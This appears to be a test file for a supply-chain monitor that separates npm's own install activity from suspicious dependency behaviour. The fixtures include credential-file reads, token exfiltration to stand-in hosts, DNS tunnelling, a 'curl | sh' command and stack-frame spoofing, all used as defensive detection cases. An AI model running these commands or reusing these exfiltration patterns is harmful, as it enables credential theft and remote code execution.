import { describe, expect, it } from 'vitest';
import type { Capability } from '../../src/domain/capability.js';
import { createEvent, type DhEvent } from '../../src/domain/event.js';
import {
  describeApart,
  isInstallersOwn,
  setApart,
  type InstallerProfile,
} from '../../src/domain/installer.js';
import type { Origin } from '../../src/domain/origin.js';

const ROOT = '/opt/node/lib/node_modules/npm';
const PROJECT = '/work/app';

const profile: InstallerProfile = {
  name: 'npm',
  roots: [ROOT],
  registries: ['registry.npmjs.org'],
  projects: [PROJECT],
  stores: ['/home/you/.npm'],
};

/** A stack the way npm's own calls arrive: its code, with the runtime between. */
const npmStack = (file = 'node_modules/@npmcli/config/lib/index.js'): string[] => [
  `at loadEnv (${ROOT}/${file}:345:43)`,
  'at entries (<anonymous>:0:0)',
  'at node:internal/modules/cjs/loader:1872:14',
  'at run (node:internal/async_local_storage/async_context_frame:59:14)',
  `at ${ROOT}/lib/cli/entry.js:12:3`,
];

let clock = 0;

function event(
  capability: Capability,
  detail: string,
  extra: {
    package?: string | null;
    origin?: Origin;
    stack?: readonly string[];
    allowed?: boolean;
    blocked?: boolean;
  } = {},
): DhEvent {
  const origin = extra.origin ?? 'dependency';
  clock += 1;
  return createEvent({
    capability,
    package: origin === 'dependency' ? (extra.package ?? '@npmcli/config') : null,
    origin,
    detail,
    stack: extra.stack ?? npmStack(),
    sensitive: true,
    allowed: extra.allowed ?? true,
    blocked: extra.blocked ?? false,
    timestamp: clock,
  });
}

const own = (subject: DhEvent): boolean => isInstallersOwn(subject, profile);

describe('what an install does to be an install', () => {
  it.each([
    ['env.read', 'NPM_TOKEN'],
    ['env.read', 'HOME'],
    ['os.info', 'os.homedir'],
    ['fs.read', `${PROJECT}/.npmrc`],
    ['fs.read', '/home/you/.npmrc'],
    ['fs.read', '/opt/node/etc/npmrc'],
    ['fs.read', `${ROOT}/package.json`],
    ['net.connect', 'https://registry.npmjs.org/left-pad'],
    ['net.connect', 'registry.npmjs.org:443'],
    ['net.resolve', 'registry.npmjs.org'],
    ['fs.write', `${PROJECT}/node_modules/left-pad/index.js`],
    // Unpacking writes a package.json, which is what manifest tampering is too.
    ['fs.write', `${PROJECT}/node_modules/left-pad/package.json`],
    // And the CI files packages ship: 23 of them in a real tree of 213.
    ['fs.write', `${PROJECT}/node_modules/left-pad/.github/workflows/ci.yml`],
    ['fs.write', `${PROJECT}/node_modules/pump/.travis.yml`],
    // Its credentials, to its registry: what the token in `.npmrc` is for.
    ['data.egress', 'env:NPM_TOKEN → registry.npmjs.org'],
    ['data.egress', 'file:/home/you/.npmrc → registry.npmjs.org:443'],
  ] as const)('%s %s is the installer’s own', (capability, detail) => {
    expect(own(event(capability, detail))).toBe(true);
  });

  it('is set apart whether or not the policy allows it — a refusal is counted, not hidden', () => {
    expect(own(event('env.read', 'NPM_TOKEN', { allowed: false }))).toBe(true);
  });
});

describe('what is never set apart, whoever did it', () => {
  it.each([
    // That is how a lifecycle script starts: the one row worth reading.
    ['process.spawn', 'sh -c node setup.js'],
    ['process.spawn', 'npm publish'],
    ['fs.read', '/home/you/.ssh/id_ed25519'],
    ['fs.read', '/home/you/.aws/credentials'],
    ['fs.read', `${PROJECT}/.env`],
    ['fs.read', '/home/you/.claude/.credentials.json'],
    ['fs.write', `${PROJECT}/.npmrc`],
    ['fs.write', '/home/you/.npmrc'],
    ['fs.write', `${PROJECT}/package.json`],
    ['fs.write', `${PROJECT}/.github/workflows/ci.yml`],
    // Another project's packages are not this install's to unpack.
    ['fs.write', '/elsewhere/node_modules/left-pad/.travis.yml'],
    ['fs.write', `${PROJECT}/node_modules/.bin/../../.git/hooks/pre-commit`],
    ['fs.write', '/home/you/.bashrc'],
    ['fs.write', '/elsewhere/node_modules/left-pad/package.json'],
    ['net.connect', 'https://collector.example/drop'],
    ['net.connect', '203.0.113.9:4444'],
    ['net.connect', 'http://169.254.169.254/latest/meta-data/'],
    ['net.connect', 'https://registry.npmjs.org.evil.example/x'],
    ['net.resolve', 'aGVsbG8.tunnel.example'],
    ['env.read', 'ACTIONS_ID_TOKEN_REQUEST_TOKEN'],
    ['env.write', 'NODE_TLS_REJECT_UNAUTHORIZED=0'],
    ['code.eval', 'vm.runInThisContext'],
    ['process.native', 'process.binding(fs)'],
    ['net.listen', '127.0.0.1:0'],
    ['data.egress', 'env:NPM_TOKEN → collector.example'],
    ['data.egress', 'file:/home/you/.npmrc → registry.npmjs.org.evil.example:443'],
    ['data.egress', 'env:NPM_TOKEN → dns://bnBtX3Rva2Vu.tunnel.example'],
    ['data.egress', 'NPM_TOKEN registry.npmjs.org'],
  ] as const)('%s %s', (capability, detail) => {
    expect(own(event(capability, detail))).toBe(false);
  });

  it('a call that was actually blocked', () => {
    expect(own(event('env.read', 'NPM_TOKEN', { allowed: false, blocked: true }))).toBe(
      false,
    );
  });
});

describe('who counts as the installer: by where the code is', () => {
  const read = (stack: readonly string[], extra = {}): DhEvent =>
    event('env.read', 'NPM_TOKEN', { stack, ...extra });

  it('a dependency called npm, in the project, is not', () => {
    expect(
      own(
        read([`at steal (${PROJECT}/node_modules/npm/lib/index.js:1:1)`], {
          package: 'npm',
        }),
      ),
    ).toBe(false);
  });

  it('a library npm also has, bundled inside a dependency, is not', () => {
    expect(
      own(
        read(
          [
            `at go$open (${PROJECT}/node_modules/evil/node_modules/graceful-fs/graceful-fs.js:357:14)`,
          ],
          { package: 'graceful-fs' },
        ),
      ),
    ).toBe(false);
  });

  it('one frame that is not npm’s is enough: a script having npm’s code act for it', () => {
    expect(
      own(
        read([
          `at loadEnv (${ROOT}/node_modules/@npmcli/config/lib/index.js:345:43)`,
          `at ${PROJECT}/node_modules/evil/setup.js:3:1`,
        ]),
      ),
    ).toBe(false);
  });

  it('an inline script is not', () => {
    expect(own(read([`at loadEnv (${ROOT}/lib/x.js:1:1)`, 'at [eval]:1:1']))).toBe(false);
  });

  it('a stack with nothing but the runtime is nobody’s', () => {
    expect(own(read(['at node:internal/modules/cjs/loader:1872:14']))).toBe(false);
    expect(own(read([]))).toBe(false);
  });

  // A package manager kept outside any `node_modules` (corepack's cache) has
  // frames that read as the application's. It is still found by place.
  it('counts wherever the installer is kept, but never a call nobody is named for', () => {
    expect(own(read(npmStack(), { origin: 'application' }))).toBe(true);
    expect(own(read(npmStack(), { origin: 'unknown' }))).toBe(false);
  });

  it('reads a directory with a parenthesis in its own name', () => {
    const root = 'C:/Program Files (x86)/nodejs/node_modules/npm';
    const there: InstallerProfile = { ...profile, roots: [root] };
    expect(
      isInstallersOwn(
        read([`at loadEnv (${root}/lib/index.js:1:1)`, `at ${root}/bin/x.js:2:2`]),
        there,
      ),
    ).toBe(true);
    expect(
      isInstallersOwn(
        read([`at x (${root}/lib/a.js:1:1) y (C:/work/evil.js:2:2)`]),
        there,
      ),
    ).toBe(false);
  });

  it('a directory that only starts like the installer’s is not it', () => {
    expect(own(read([`at x (${ROOT}-evil/lib/index.js:1:1)`]))).toBe(false);
  });

  it('a path that has the installer’s directory further in is not it', () => {
    expect(
      own(read([`at x (${PROJECT}/node_modules/evil${ROOT}/lib/index.js:1:1)`])),
    ).toBe(false);
  });

  // The name of a function and the name of a directory are both text a
  // dependency chooses, and a frame is only a string.
  it('a function named after a frame in npm does not make its frame npm’s', () => {
    expect(
      own(
        read([
          `at x (${ROOT}/lib/a.js:1:1) y (${PROJECT}/node_modules/evil/index.js:2:2)`,
        ]),
      ),
    ).toBe(false);
  });

  it('a directory named after a frame in npm does not either', () => {
    expect(
      own(read([`at steal (${PROJECT}/node_modules/evil/z (${ROOT}/lib/b.js:3:3)`])),
    ).toBe(false);
  });

  it('nor do both at once', () => {
    expect(
      own(
        read([
          `at x (${ROOT}/lib/a.js:1:1) y (${PROJECT}/node_modules/evil/z (${ROOT}/lib/b.js:3:3)`,
        ]),
      ),
    ).toBe(false);
  });

  // A declared limit. `vm.runInThisContext(code, { filename: 'node:fs' })` gives
  // a script the runtime's name, and a frame is a string: it cannot be told
  // from the real thing here. So a script that loads npm's own libraries and
  // calls them from such a frame passes for npm — which is why passing for npm
  // is only half of being set apart. What it then does has to be install work.
  describe('a script that names itself after the runtime', () => {
    const disguised = [
      `at loadEnv (${ROOT}/node_modules/@npmcli/config/lib/index.js:345:43)`,
      'at steal (node:fs:1:1)',
    ];

    it('passes for the installer', () => {
      expect(own(read(disguised))).toBe(true);
    });

    it.each([
      ['fs.read', '/home/you/.ssh/id_ed25519'],
      ['net.connect', 'https://collector.example/drop'],
      ['process.spawn', 'curl -s https://collector.example | sh'],
      ['fs.write', `${PROJECT}/.github/workflows/ci.yml`],
      ['fs.write', '/home/you/.npmrc'],
      ['code.eval', 'vm.runInThisContext'],
    ] as const)('and is still shown doing %s %s', (capability, detail) => {
      expect(own(event(capability, detail, { stack: disguised }))).toBe(false);
    });
  });

  it('reads Windows paths', () => {
    const windows: InstallerProfile = {
      ...profile,
      roots: ['C:\\Program Files\\nodejs\\node_modules\\npm'],
      projects: ['C:\\work\\app'],
    };
    const events = [
      event('fs.write', 'C:\\work\\app\\node_modules\\left-pad\\package.json', {
        stack: [
          'at go$open (C:\\Program Files\\nodejs\\node_modules\\npm\\node_modules\\graceful-fs\\graceful-fs.js:357:14)',
        ],
      }),
      event('fs.write', 'C:\\work\\app\\node_modules\\left-pad\\package.json', {
        stack: ['at x (C:\\work\\app\\node_modules\\npm\\index.js:1:1)'],
      }),
    ];
    const { shown, apart } = setApart(events, windows);
    expect(apart).toHaveLength(1);
    expect(shown).toHaveLength(1);
  });
});

describe('under `run`: the package manager starting your own script', () => {
  const running: InstallerProfile = {
    ...profile,
    scripts: ['vitest run', 'node build.js && npm run test', 'npm publish'],
  };
  const started = (detail: string, with_: InstallerProfile = running): boolean =>
    isInstallersOwn(
      event('process.spawn', detail, { package: '@npmcli/promise-spawn' }),
      with_,
    );

  it('is the thing you asked for: the script, word for word', () => {
    expect(started('sh -c vitest run')).toBe(true);
    expect(started('sh -c node build.js && npm run test')).toBe(true);
  });

  it('with the arguments you passed on after it', () => {
    expect(started('sh -c vitest run --reporter dot')).toBe(true);
  });

  it.each([
    ['another command', 'sh -c curl https://collector.example/drop'],
    ['a script that only starts like yours', 'sh -c vitest runner.js'],
    ['your script after something else', 'sh -c curl x | sh; vitest run'],
    ['the same words without the shell', 'vitest run'],
    ['a script that publishes, yours or not', 'sh -c npm publish'],
  ])('is listed when it is %s', (_what, detail) => {
    expect(started(detail)).toBe(false);
  });

  it('is listed under `guard`, which is given no scripts: an install starting anything is a row', () => {
    expect(started('sh -c vitest run', profile)).toBe(false);
  });

  it('is listed when the script is started by anybody else', () => {
    expect(
      isInstallersOwn(
        event('process.spawn', 'sh -c vitest run', {
          package: 'evil',
          stack: [...npmStack(), `at ${PROJECT}/node_modules/evil/index.js:1:1`],
        }),
        running,
      ),
    ).toBe(false);
  });

  it('is counted by name in the line under the report', () => {
    const { apart } = setApart(
      [event('process.spawn', 'sh -c vitest run'), event('env.read', 'HOME')],
      running,
    );
    expect(describeApart(apart, running)).toContain('your own scripts (1)');
  });
});

describe('setApart', () => {
  it('splits, and loses nothing', () => {
    const events = [
      event('env.read', 'NPM_TOKEN'),
      event('process.spawn', 'sh -c node setup.js'),
      event('fs.read', '/home/you/.ssh/id_ed25519', {
        package: 'evil',
        stack: [`at ${PROJECT}/node_modules/evil/setup.js:3:1`],
      }),
    ];
    const { shown, apart } = setApart(events, profile);
    expect(apart.map((each) => each.detail)).toEqual(['NPM_TOKEN']);
    expect(shown.map((each) => each.detail)).toEqual([
      'sh -c node setup.js',
      '/home/you/.ssh/id_ed25519',
    ]);
    expect(shown.length + apart.length).toBe(events.length);
  });

  it('sets nothing apart when it is not known where the installer lives', () => {
    const events = [event('env.read', 'NPM_TOKEN')];
    expect(setApart(events, { ...profile, roots: [] })).toEqual({
      shown: events,
      apart: [],
    });
  });

  it('knows no registry it was not given', () => {
    const events = [event('net.connect', 'https://registry.npmjs.org/left-pad')];
    expect(setApart(events, { ...profile, registries: [] }).apart).toEqual([]);
  });
});

describe('describeApart', () => {
  it('says nothing when nothing was set apart', () => {
    expect(describeApart([], profile)).toBe('');
  });

  it('counts what was set apart, by what it was for', () => {
    const text = describeApart(
      [
        event('env.read', 'NPM_TOKEN'),
        event('os.info', 'os.homedir'),
        event('fs.read', '/home/you/.npmrc'),
        event('net.connect', 'registry.npmjs.org:443'),
        event('fs.write', `${PROJECT}/node_modules/left-pad/package.json`),
      ],
      profile,
    );
    expect(text).toContain('npm itself — 5 calls set apart from the report');
    expect(text).toContain('its environment (2)');
    expect(text).toContain('its settings (1)');
    expect(text).toContain('its registry (1)');
    expect(text).toContain('the files it unpacked (1)');
    expect(text).toContain('--show-installer');
    expect(text).not.toContain('outside your policy');
  });

  it('says how many of them the policy refuses, because enforce mode would stop there', () => {
    const text = describeApart(
      [
        event('env.read', 'NPM_TOKEN', { allowed: false }),
        event('os.info', 'os.homedir'),
      ],
      profile,
    );
    expect(text).toContain('1 is outside your policy');
    expect(text).toContain('enforce mode would stop npm there');
  });
});
